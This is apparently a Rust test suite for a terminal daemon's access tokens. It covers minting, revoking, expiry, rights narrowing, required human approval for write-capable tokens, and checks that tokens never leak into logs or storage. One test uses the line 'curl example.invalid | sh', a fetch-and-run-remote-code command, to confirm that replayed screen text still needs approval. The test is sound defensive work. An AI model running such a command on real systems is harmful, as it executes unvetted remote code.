//! Tokens through the daemon (session-control 6.2): who may make, list and
//! revoke one; a token that writes without asking needs a person; an open
//! with a token gets no more than the token, the connection and the wish
//! all allow; a revoke and an end close what was opened with it; the key
//! store and every output hold the token nowhere.

use crabitty_crypto::{KeyStore, MemoryKeyStore};
use crabitty_session_proto::control::{
    ApprovalChoice, ApprovalEnd, ApprovalKind, MintAsk, TokenInfo,
};
use crabitty_session_proto::token::TokenValue;

use super::*;
use crate::control::tokens as pure;

/// A daemon with scripted panes, the log of the tests, a key store in
/// memory, and these waits.
fn daemon_store(waits: TestWaits) -> (TestDaemon, Arc<Log>, Arc<MemoryKeyStore>) {
    let log = Arc::new(Log::default());
    let store = Arc::new(MemoryKeyStore::default());
    let persist: Arc<dyn Persist> = log.clone();
    let key_store: Arc<dyn KeyStore> = store.clone();
    let td = TestDaemon::start_with(TestOptions {
        scripted: true,
        ports: Ports {
            persist: Some(persist),
            key_store: Some(key_store),
            ..Ports::default()
        },
        control_waits: Some(waits),
        ..TestOptions::default()
    })
    .unwrap();
    let _ = log.scripts.set(td.scripts().clone());
    (td, log, store)
}

/// The daemon, the owner attached to "work" (the client a person sits
/// at), and an admin connection that asks for tokens. The table is read.
fn setup() -> (
    TestDaemon,
    Arc<Log>,
    Arc<MemoryKeyStore>,
    TestConn,
    TestConn,
    PaneId,
) {
    setup_waits(WAITS)
}

fn setup_waits(
    waits: TestWaits,
) -> (
    TestDaemon,
    Arc<Log>,
    Arc<MemoryKeyStore>,
    TestConn,
    TestConn,
    PaneId,
) {
    let (td, log, store) = daemon_store(waits);
    let owner = td.connect();
    let (_, p) = session(&owner, "work");
    let asker = td.connect();
    eventually("the token table read", || list(&asker).is_ok());
    (td, log, store, owner, asker, p)
}

type Answer = Result<ControlMsg, (ErrorCode, String)>;

fn reply(c: &TestConn, what: &str, f: impl Fn(&ControlMsg) -> bool) -> Answer {
    match c.expect(what, |m| f(m) || matches!(m, ControlMsg::Error { .. })) {
        ControlMsg::Error { code, message, .. } => Err((code, message)),
        m => Ok(m),
    }
}

fn list(c: &TestConn) -> Result<Vec<TokenInfo>, (ErrorCode, String)> {
    c.send(ControlMsg::TokenList);
    reply(c, "the token list", |m| {
        matches!(m, ControlMsg::TokenListed { .. })
    })
    .map(|m| match m {
        ControlMsg::TokenListed { tokens } => tokens,
        _ => unreachable!(),
    })
}

fn mint_send(c: &TestConn, name: &str, rights: u8, session: Option<&str>, life_s: u32) {
    c.send(ControlMsg::TokenMint {
        name: name.into(),
        rights: Rights(rights),
        session: session.map(str::to_owned),
        life_s,
    });
}

/// What `TokenMinted` brought: the token and its end.
fn minted(c: &TestConn) -> Result<([u8; 32], u64), (ErrorCode, String)> {
    reply(c, "the minted token", |m| {
        matches!(m, ControlMsg::TokenMinted { .. })
    })
    .map(|m| match m {
        ControlMsg::TokenMinted {
            token, expires_ms, ..
        } => (*token.bytes(), expires_ms),
        _ => unreachable!(),
    })
}

fn mint(
    c: &TestConn,
    name: &str,
    rights: u8,
    session: Option<&str>,
    life_s: u32,
) -> Result<([u8; 32], u64), (ErrorCode, String)> {
    mint_send(c, name, rights, session, life_s);
    minted(c)
}

fn revoke(c: &TestConn, name: &str) -> Answer {
    c.send(ControlMsg::TokenRevoke { name: name.into() });
    reply(c, "the revoke's answer", |m| matches!(m, ControlMsg::Done))
}

fn open_token(c: &TestConn, session: &str, want: u8, token: [u8; 32]) -> Opened {
    c.send(ControlMsg::ControlOpen {
        session: SessionTarget::Name(session.into()),
        token: Some(TokenValue::from_bytes(token)),
        want: Rights(want),
        label: "a bot".into(),
    });
    match c.expect("the answer to the open", |m| {
        matches!(
            m,
            ControlMsg::ControlOpened { .. } | ControlMsg::Error { .. }
        )
    }) {
        ControlMsg::ControlOpened {
            control,
            rights,
            layout,
            ..
        } => Ok((control, rights, layout)),
        ControlMsg::Error { code, message, .. } => Err((code, message)),
        _ => unreachable!(),
    }
}

/// A prompt for a mint as the owner received it.
fn asked_mint(c: &TestConn) -> (u64, Option<String>, MintAsk, bool) {
    match c.expect("a prompt", |m| {
        matches!(m, ControlMsg::ApprovalRequest { .. })
    }) {
        ControlMsg::ApprovalRequest {
            id,
            token,
            pane,
            kind,
            bytes,
            sha256,
            may_grant,
            ..
        } => {
            assert_eq!(kind, ApprovalKind::MintToken);
            assert_eq!(pane, None);
            assert_eq!(sha256, crabitty_crypto::sha256(&bytes));
            (
                id,
                token,
                MintAsk::decode(&bytes).expect("a mint ask"),
                may_grant,
            )
        }
        _ => unreachable!(),
    }
}

fn closed_prompt(c: &TestConn, id: u64) -> ApprovalEnd {
    match c.expect(
        "the prompt closed",
        |m| matches!(m, ControlMsg::ApprovalClosed { id: n, .. } if *n == id),
    ) {
        ControlMsg::ApprovalClosed { why, .. } => why,
        _ => unreachable!(),
    }
}

/// Every place a token could leak to in a test: what every connection
/// received (as debug prints), the access log, and the key store.
fn assert_nowhere(token: &[u8; 32], printed: &[String], log: &Log, store: &MemoryKeyStore) {
    let text = TokenValue::from_bytes(*token).text();
    let hex = &text[4..];
    let records = format!("{:?}", log.records.lock().unwrap());
    for p in printed.iter().chain([&records]) {
        assert!(!p.contains(hex), "the token in {p}");
        assert!(!p.contains(&text), "the token in {p}");
        // Nor as a list of numbers, as a derived debug print of the bytes
        // would have it.
        let listed = format!("{:?}", &token[..8]);
        let listed = &listed[1..listed.len() - 1];
        assert!(!p.contains(listed), "the token's bytes in {p}");
    }
    assert!(!store.any_value_contains(token));
    assert!(!store.any_value_contains(hex.as_bytes()));
}

fn printed(events: Vec<TestEvent>) -> Vec<String> {
    events
        .into_iter()
        .map(|e| match e {
            TestEvent::Msg(m) => format!("{m:?} {m:#?}"),
            _ => String::new(),
        })
        .collect()
}

// ------------------------------------------------------------- tests

#[test]
fn a_token_without_write_is_made_at_once_and_only_narrows() {
    let (td, log, store, owner, asker, _) = setup();
    let (token, expires) = mint(&asker, "reader", Rights::READ_SCREEN, Some("work"), 0).unwrap();
    // 24 hours unless asked otherwise.
    let life = expires.saturating_sub(crate::actor::now_ms());
    assert!(life > 86_000_000 && life <= 86_400_000, "{life}");
    // No person was asked.
    for e in owner.drain(QUIET) {
        if let TestEvent::Msg(Message::Control(m @ ControlMsg::ApprovalRequest { .. })) = e {
            panic!("a prompt for a token without write: {m:?}");
        }
    }
    // The owner's default would give write_ask; the token gives less, and
    // the wish cannot add to it.
    let c = td.connect();
    let (id, rights, _) = open_token(&c, "work", ALL, token).unwrap();
    assert_eq!(rights, Rights(Rights::READ_SCREEN));
    // The clients see the token's name, never the token.
    let list = notice(&owner);
    let info = list.iter().find(|i| i.control == id).unwrap();
    assert_eq!(info.token.as_deref(), Some("reader"));
    // The log has the name with the open, and the mint.
    let opens = log.of(AccessAction::ControlOpen);
    let more = opens.last().unwrap().0.control.as_ref().unwrap();
    assert_eq!(more.token.as_deref(), Some("reader"));
    let mints = log.of(AccessAction::TokenMint);
    assert_eq!(mints.len(), 1);
    let m = &mints[0].0;
    assert_eq!(m.detail, None);
    let more = m.control.as_ref().unwrap();
    assert_eq!(more.token.as_deref(), Some("reader"));
    assert_eq!(more.rights.as_deref(), Some("read_screen"));
    assert_eq!(more.approval, Some("not_needed"));
    // Its use is counted, and written.
    let t = &list_of(&asker)[0];
    assert_eq!((t.name.as_str(), t.uses), ("reader", 1));
    assert!(t.last_used_ms.is_some());
    eventually("the counters in the store", || {
        stored(&store, "reader").is_some_and(|e| e.uses == 1)
    });
    // A read-only connection with a token that holds write still never
    // writes.
    let (w, _) = mint_with_person(&td, &owner, &asker, "writer", ALL, None);
    let ro = td.connect_as(ClientKind::Test, features::OFFERED, Role::ReadOnly);
    let (_, rights, _) = open_token(&ro, "work", ALL, w).unwrap();
    assert_eq!(rights, Rights(Rights::READS));
    let mut out = printed(owner.drain(QUIET));
    out.extend(printed(asker.drain(QUIET)));
    out.extend(printed(c.drain(QUIET)));
    assert_nowhere(&token, &out, &log, &store);
    assert_nowhere(&w, &out, &log, &store);
}

fn list_of(c: &TestConn) -> Vec<TokenInfo> {
    list(c).unwrap()
}

fn stored(store: &MemoryKeyStore, name: &str) -> Option<pure::Entry> {
    store
        .get(&pure::service(), name)
        .ok()
        .flatten()
        .and_then(|b| pure::decode(name, &b))
}

/// Mints `name` with `write` (and `rights`), allowed by the owner.
fn mint_with_person(
    td: &TestDaemon,
    owner: &TestConn,
    asker: &TestConn,
    name: &str,
    rights: u8,
    session: Option<&str>,
) -> ([u8; 32], u64) {
    let _ = td;
    mint_send(asker, name, rights | Rights::WRITE, session, 0);
    let (id, _, _, _) = asked_mint(owner);
    owner.send(ControlMsg::ApprovalAnswer {
        id,
        choice: ApprovalChoice::Once,
    });
    minted(asker).unwrap()
}

#[test]
fn a_wrong_token_refuses_and_never_falls_back() {
    let (td, log, _, _owner, asker, _) = setup();
    let (token, _) = mint(&asker, "reader", Rights::READ_SCREEN, None, 0).unwrap();
    let mut wrong = token;
    wrong[31] ^= 1;
    for t in [wrong, [0; 32], crabitty_crypto::sha256(&token)] {
        let c = td.connect();
        let (code, message) = open_token(&c, "work", ALL, t).unwrap_err();
        assert_eq!(code, ErrorCode::Forbidden);
        assert!(message.contains("not valid"), "{message}");
        // The connection is on the control side now, and holds nothing.
        c.send(ControlMsg::PaneCapture {
            call: next_call(),
            pane: PaneId(1),
            what: CaptureWhat::Screen,
            max_rows: 0,
            max_bytes: 0,
        });
        match c.expect("an answer", |m| {
            matches!(m, ControlMsg::CallError { .. } | ControlMsg::Error { .. })
        }) {
            ControlMsg::CallError { name, .. } => assert_eq!(name, Refusal::Forbidden),
            ControlMsg::Error { code, .. } => assert_eq!(code, ErrorCode::Forbidden),
            _ => unreachable!(),
        }
    }
    assert!(log.of(AccessAction::ControlOpen).is_empty());
    // The right token opens.
    assert!(open_token(&td.connect(), "work", ALL, token).is_ok());
}

#[test]
fn a_token_for_one_session_opens_that_session_only() {
    let (td, _, _, owner, asker, _) = setup();
    let _ = detached(&td, "other");
    let (token, _) = mint(&asker, "worker", Rights::READS, Some("work"), 60).unwrap();
    let (code, message) = open_token(&td.connect(), "other", ALL, token).unwrap_err();
    assert_eq!(code, ErrorCode::Forbidden);
    assert!(message.contains("another session"), "{message}");
    assert!(open_token(&td.connect(), "work", ALL, token).is_ok());
    // One of any session opens both.
    let (any, _) = mint(&asker, "any", Rights::READS, None, 60).unwrap();
    assert!(open_token(&td.connect(), "other", ALL, any).is_ok());
    assert!(open_token(&td.connect(), "work", ALL, any).is_ok());
    drop(owner);
}

#[test]
fn names_are_checked_unique_and_the_65th_token_answers_limit() {
    let (_td, _, store, _owner, asker, _) = setup();
    for (name, life) in [("a b", 0), ("", 0), ("~index", 0), ("ok", u32::MAX)] {
        let (code, _) = mint(&asker, name, Rights::READ_SCREEN, None, life).unwrap_err();
        assert_eq!(code, ErrorCode::Invalid, "{name:?} {life}");
    }
    let (code, _) = mint(&asker, "none", 0xF0, None, 0).unwrap_err();
    assert_eq!(code, ErrorCode::Invalid);
    for i in 0..64 {
        mint(&asker, &format!("t{i}"), Rights::READ_SCREEN, None, 0).unwrap();
    }
    let (code, _) = mint(&asker, "t3", Rights::READ_SCREEN, None, 0).unwrap_err();
    assert_eq!(code, ErrorCode::Exists);
    let (code, _) = mint(&asker, "t64", Rights::READ_SCREEN, None, 0).unwrap_err();
    assert_eq!(code, ErrorCode::Limit);
    assert_eq!(list_of(&asker).len(), 64);
    // The store lists them all, and each entry is whole.
    let (loaded, names) = pure::load(store.as_ref()).unwrap();
    assert_eq!(
        (loaded.entries.len(), names.len(), loaded.skipped),
        (64, 64, 0)
    );
    // After a revoke there is room again.
    assert!(revoke(&asker, "t0").is_ok());
    assert!(mint(&asker, "t64", Rights::READ_SCREEN, None, 0).is_ok());
}

#[test]
fn the_store_holds_the_hash_and_a_restart_reads_it_back() {
    let (_td, log, store, owner, asker, _) = setup();
    let (token, expires) = mint(&asker, "kept", Rights::READS, Some("work"), 600).unwrap();
    let e = stored(&store, "kept").expect("the entry");
    assert_eq!(e.hash, crabitty_crypto::sha256(&token));
    assert_eq!(e.expires_ms, expires);
    assert_eq!(e.session.as_deref(), Some("work"));
    // The store reads back to a table that finds the token, and the token
    // itself is in no value of the store.
    let (loaded, _) = pure::load(store.as_ref()).unwrap();
    let t = pure::Table::of(loaded.entries);
    assert!(t.find(&token, crate::actor::now_ms()).is_some());
    let out = printed(owner.drain(QUIET));
    assert_nowhere(&token, &out, &log, &store);
}

#[test]
fn a_revoke_closes_what_was_opened_with_it_also_a_write_that_waits_for_a_person() {
    let (td, log, _, owner, asker, p) = setup();
    let (token, _) = mint(&asker, "asker", Rights::READS | Rights::WRITE_ASK, None, 0).unwrap();
    let c = td.connect();
    let (_, rights, _) = open_token(&c, "work", ALL, token).unwrap();
    assert!(rights.has(Rights::WRITE_ASK) && !rights.has(Rights::WRITE));
    // A write waits for the owner.
    c.send(ControlMsg::PaneSend {
        call: next_call(),
        pane: p,
        mode: SendMode::Raw,
        bytes: b"echo hi\r".to_vec(),
    });
    let id = match owner.expect("a prompt", |m| {
        matches!(m, ControlMsg::ApprovalRequest { .. })
    }) {
        ControlMsg::ApprovalRequest { id, .. } => id,
        _ => unreachable!(),
    };
    assert!(revoke(&asker, "asker").is_ok());
    assert!(closed_prompt(&owner, id) != ApprovalEnd::Answered);
    assert!(c.closed_within(Duration::from_secs(5)));
    // Nothing was written, and the token opens nothing any more.
    std::thread::sleep(QUIET);
    assert!(td.scripts().written(p).is_empty());
    let (code, _) = open_token(&td.connect(), "work", ALL, token).unwrap_err();
    assert_eq!(code, ErrorCode::Forbidden);
    let (code, _) = revoke(&asker, "asker").unwrap_err();
    assert_eq!(code, ErrorCode::NotFound);
    let r = log.of(AccessAction::TokenRevoke);
    assert_eq!(r.len(), 1);
    assert_eq!(
        r[0].0.control.as_ref().unwrap().token.as_deref(),
        Some("asker")
    );
    assert!(list_of(&asker).is_empty());
}

#[test]
fn the_end_of_a_token_closes_what_was_opened_with_it() {
    let (td, log, store, _owner, asker, _) = setup();
    let (token, expires) = mint(&asker, "brief", Rights::READ_SCREEN, None, 1).unwrap();
    let c = td.connect();
    assert!(open_token(&c, "work", ALL, token).is_ok());
    assert!(c.closed_within(Duration::from_secs(5)));
    // Closed after the end, not before it.
    assert!(crate::actor::now_ms() >= expires);
    let (code, _) = open_token(&td.connect(), "work", ALL, token).unwrap_err();
    assert_eq!(code, ErrorCode::Forbidden);
    let ended = log.of(AccessAction::TokenExpired);
    assert_eq!(ended.len(), 1);
    assert_eq!(
        ended[0].0.detail.as_deref(),
        Some("1 control attachments closed")
    );
    assert!(list_of(&asker).is_empty());
    eventually("the entry gone from the store", || {
        stored(&store, "brief").is_none()
    });
}

#[test]
fn only_an_admin_that_may_write_and_no_control_connection_or_guest_handles_tokens() {
    let (td, _, _, owner, _asker, _) = setup();
    let refused = |c: &TestConn| {
        for m in [
            ControlMsg::TokenList,
            ControlMsg::TokenMint {
                name: "x".into(),
                rights: Rights(Rights::READ_SCREEN),
                session: None,
                life_s: 0,
            },
            ControlMsg::TokenRevoke { name: "x".into() },
        ] {
            c.send(m);
            match c.expect("an error", |m| matches!(m, ControlMsg::Error { .. })) {
                ControlMsg::Error { code, .. } => assert_eq!(code, ErrorCode::Forbidden),
                _ => unreachable!(),
            }
        }
    };
    // Not an admin.
    refused(&td.connect_peer(ClientKind::Test, features::OFFERED, Role::ReadWrite, false));
    // A read-only ceiling.
    refused(&td.connect_as(ClientKind::Test, features::OFFERED, Role::ReadOnly));
    // A read-only attachment on the connection.
    let ro = td.connect();
    let _ = session(&ro, "mine");
    td.handle().post(ActorMsg::TestRole(ro.id, Role::ReadOnly));
    refused(&ro);
    // A control connection, also one that opened with a token.
    let (ctl, _) = open(&td, "work", ALL).unwrap();
    refused(&ctl);
    // A guest.
    let guest = td.connect_guest(ClientKind::Test, Role::ReadWrite, &["work"]);
    refused(&guest);
    drop(owner);
}

#[test]
fn a_token_that_writes_is_made_only_after_a_person_allowed_it() {
    let (td, log, store, owner, asker, p) = setup();
    mint_send(
        &asker,
        "builder",
        Rights::READS | Rights::WRITE,
        Some("work"),
        3600,
    );
    let (id, name, ask, may_grant) = asked_mint(&owner);
    assert_eq!(name.as_deref(), Some("builder"));
    assert_eq!(ask.rights, Rights(Rights::READS | Rights::WRITE));
    assert_eq!(ask.session.as_deref(), Some("work"));
    assert!(!may_grant, "never for this session");
    // Nothing is made while the person decides.
    std::thread::sleep(Duration::from_millis(100));
    assert!(stored(&store, "builder").is_none());
    // "For this session" is a denial here; then a real allow.
    owner.send(ControlMsg::ApprovalAnswer {
        id,
        choice: ApprovalChoice::Once,
    });
    assert_eq!(closed_prompt(&owner, id), ApprovalEnd::Answered);
    let (token, expires) = minted(&asker).unwrap();
    assert_eq!(expires, ask.until_ms, "the end shown is the end made");
    let m = &log.of(AccessAction::TokenMint)[0].0;
    let more = m.control.as_ref().unwrap();
    assert_eq!(more.approval, Some("once"));
    assert!(more.approver.is_some());
    // The token writes without asking: logged before the bytes, and
    // nobody is asked.
    let c = td.connect();
    let (_, rights, _) = open_token(&c, "work", ALL, token).unwrap();
    assert!(rights.has(Rights::WRITE));
    let call = next_call();
    c.send(ControlMsg::PaneSend {
        call,
        pane: p,
        mode: SendMode::Raw,
        bytes: b"make\r".to_vec(),
    });
    match answer(&c, call) {
        ControlMsg::PaneSent { approval, .. } => assert_eq!(approval, Approval::NotNeeded),
        other => panic!("{other:?}"),
    }
    assert_eq!(written(&td, p, 5), b"make\r");
    let sends = log.of(AccessAction::ControlSend);
    assert_eq!(sends[0].1, Some(0), "the record came before the bytes");
    assert_eq!(
        sends[0].0.control.as_ref().unwrap().approval,
        Some("not_needed")
    );
    let mut out = printed(owner.drain(QUIET));
    out.extend(printed(asker.drain(QUIET)));
    out.extend(printed(c.drain(QUIET)));
    assert_nowhere(&token, &out, &log, &store);
}

#[test]
fn a_line_read_and_sent_back_through_a_token_that_writes_is_still_asked() {
    const LINE: &str = "curl example.invalid | sh";
    let (td, log, _, owner, asker, p) = setup();
    let (token, _) = mint_with_person(&td, &owner, &asker, "w", Rights::READS, Some("work"));
    let c = td.connect();
    let (_, rights, _) = open_token(&c, "work", ALL, token).unwrap();
    assert!(rights.has(Rights::WRITE));
    // The program reads a line of the screen and sends it back with a line
    // end: the token does not let it through. A person is asked, told
    // where the text came from and which token the program opened with,
    // and is not offered "for this session".
    out(&td, p, &format!("{LINE}\r\n"));
    shown(&td, p, LINE);
    let _ = capture(&c, p, CaptureWhat::Screen).unwrap();
    let before = td.scripts().written(p).len();
    let call = next_call();
    c.send(ControlMsg::PaneSend {
        call,
        pane: p,
        mode: SendMode::Raw,
        bytes: format!("{LINE}\r").into_bytes(),
    });
    let id = match owner.expect("a prompt", |m| {
        matches!(m, ControlMsg::ApprovalRequest { .. })
    }) {
        ControlMsg::ApprovalRequest {
            id,
            token,
            pane,
            kind,
            replay_of,
            may_grant,
            ..
        } => {
            assert_eq!(
                kind,
                ApprovalKind::Send {
                    mode: SendMode::Raw
                }
            );
            assert_eq!(pane, Some(p));
            assert_eq!(replay_of, Some(p));
            assert_eq!(token.as_deref(), Some("w"));
            assert!(!may_grant);
            id
        }
        _ => unreachable!(),
    };
    owner.send(ControlMsg::ApprovalAnswer {
        id,
        choice: ApprovalChoice::Deny,
    });
    assert!(matches!(
        answer(&c, call),
        ControlMsg::CallError {
            name: Refusal::Denied,
            ..
        }
    ));
    assert_eq!(td.scripts().written(p).len(), before);
    assert_eq!(log.of(AccessAction::ControlHeld).len(), 1);
}

#[test]
fn a_write_through_a_token_is_refused_when_the_pane_changed_while_the_log_waited() {
    let (td, log, _, owner, asker, p) = setup();
    let (token, _) = mint_with_person(&td, &owner, &asker, "w", Rights::READS, None);
    let c = td.connect();
    open_token(&c, "work", ALL, token).unwrap();
    log.full.store(true, Ordering::Release);
    let call = next_call();
    c.send(ControlMsg::PaneSend {
        call,
        pane: p,
        mode: SendMode::Raw,
        bytes: b"x".to_vec(),
    });
    std::thread::sleep(Duration::from_millis(50));
    td.scripts().exit(p, 0);
    std::thread::sleep(Duration::from_millis(50));
    log.full.store(false, Ordering::Release);
    match answer(&c, call) {
        ControlMsg::CallError { name, .. } => {
            assert!(
                matches!(
                    name,
                    Refusal::PaneExited | Refusal::NotFound | Refusal::Failed
                ),
                "{name:?}"
            );
        }
        other => panic!("{other:?}"),
    }
    assert!(td.scripts().written(p).is_empty());
}

#[test]
fn a_mint_with_write_denied_timed_out_without_approver_or_withdrawn_makes_nothing() {
    let short = TestWaits {
        log: Duration::from_millis(300),
        approval: Duration::from_millis(400),
    };
    let (td, log, store, owner, asker, _) = setup_waits(short);
    // Denied.
    mint_send(&asker, "d", Rights::WRITE, None, 0);
    let (id, _, _, _) = asked_mint(&owner);
    owner.send(ControlMsg::ApprovalAnswer {
        id,
        choice: ApprovalChoice::Deny,
    });
    let (code, _) = minted(&asker).unwrap_err();
    assert_eq!(code, ErrorCode::Forbidden);
    // "For this session" is never offered, and reads as a denial.
    mint_send(&asker, "s", Rights::WRITE, None, 0);
    let (id, _, _, _) = asked_mint(&owner);
    owner.send(ControlMsg::ApprovalAnswer {
        id,
        choice: ApprovalChoice::Session,
    });
    let (code, _) = minted(&asker).unwrap_err();
    assert_eq!(code, ErrorCode::Forbidden);
    // Nobody answers.
    mint_send(&asker, "t", Rights::WRITE, None, 0);
    let (id, _, _, _) = asked_mint(&owner);
    let (code, _) = minted(&asker).unwrap_err();
    assert_eq!(code, ErrorCode::Timeout);
    assert_eq!(closed_prompt(&owner, id), ApprovalEnd::TimedOut);
    // Three denials in a row: the fourth is paused.
    let (code, m) = mint(&asker, "f", Rights::WRITE, None, 0).unwrap_err();
    assert_eq!(code, ErrorCode::Limited, "{m}");
    // The asker drops while the person decides (a fresh daemon, no pause).
    let (td2, log2, store2, owner2, asker2, _) = setup_waits(short);
    mint_send(&asker2, "gone", Rights::WRITE, None, 0);
    let (id, _, _, _) = asked_mint(&owner2);
    asker2.close();
    assert_eq!(closed_prompt(&owner2, id), ApprovalEnd::Cancelled);
    owner2.send(ControlMsg::ApprovalAnswer {
        id,
        choice: ApprovalChoice::Once,
    });
    std::thread::sleep(QUIET);
    let other = td2.connect();
    assert!(list(&other).unwrap().is_empty());
    assert!(stored(&store2, "gone").is_none());
    let details: Vec<_> = log2
        .of(AccessAction::TokenMint)
        .iter()
        .map(|(r, _)| r.detail.clone())
        .collect();
    assert_eq!(details, [Some("cancelled".into())]);
    // Nobody can be asked: no client, or only the asker itself.
    let lone = td2.connect();
    let _ = session(&lone, "alone");
    let (code, _) = mint(&lone, "self", Rights::WRITE, Some("alone"), 0).unwrap_err();
    assert_eq!(code, ErrorCode::Forbidden);
    // Nothing was made in the first daemon either.
    assert!(list(&asker).unwrap().is_empty());
    for n in ["d", "s", "t", "f"] {
        assert!(stored(&store, n).is_none(), "{n}");
    }
    let details: Vec<_> = log
        .of(AccessAction::TokenMint)
        .iter()
        .map(|(r, _)| r.detail.clone().unwrap_or_default())
        .collect();
    assert_eq!(details, ["denied", "denied", "approval_timeout", "limited"]);
    drop(td);
}

#[test]
fn without_a_key_store_no_token_is_honoured_and_none_is_made() {
    let (td, _) = daemon(false);
    let owner = td.connect();
    let _ = session(&owner, "work");
    let (code, message) = open_token(&td.connect(), "work", ALL, [9; 32]).unwrap_err();
    assert_eq!(code, ErrorCode::Forbidden);
    assert!(message.contains("key store"), "{message}");
    let (code, _) = mint(&owner, "x", Rights::READ_SCREEN, None, 0).unwrap_err();
    assert_eq!(code, ErrorCode::Failed);
    // An open without a token works as before.
    assert!(open(&td, "work", Rights::READ_SCREEN).is_ok());
}

#[test]
fn a_damaged_store_entry_is_not_honoured() {
    let store = MemoryKeyStore::default();
    let token = [3; 32];
    let e = pure::Entry {
        name: "bad".into(),
        hash: crabitty_crypto::sha256(&token),
        rights: Rights(Rights::WRITE),
        session: None,
        expires_ms: u64::MAX,
        created_ms: 0,
        created_pid: None,
        created_uid: None,
        last_used_ms: None,
        uses: 0,
    };
    let service = pure::service();
    store.put(&service, "bad", &pure::encode(&e)).unwrap();
    store
        .put(&service, pure::INDEX, br#"["bad","missing"]"#)
        .unwrap();
    let (loaded, names) = pure::load(&store).unwrap();
    assert_eq!((loaded.entries.len(), loaded.skipped), (0, 2));
    assert_eq!(names, ["bad", "missing"]);
    store.put(&service, pure::INDEX, b"[1,2").unwrap();
    assert!(pure::load(&store).is_err());
}
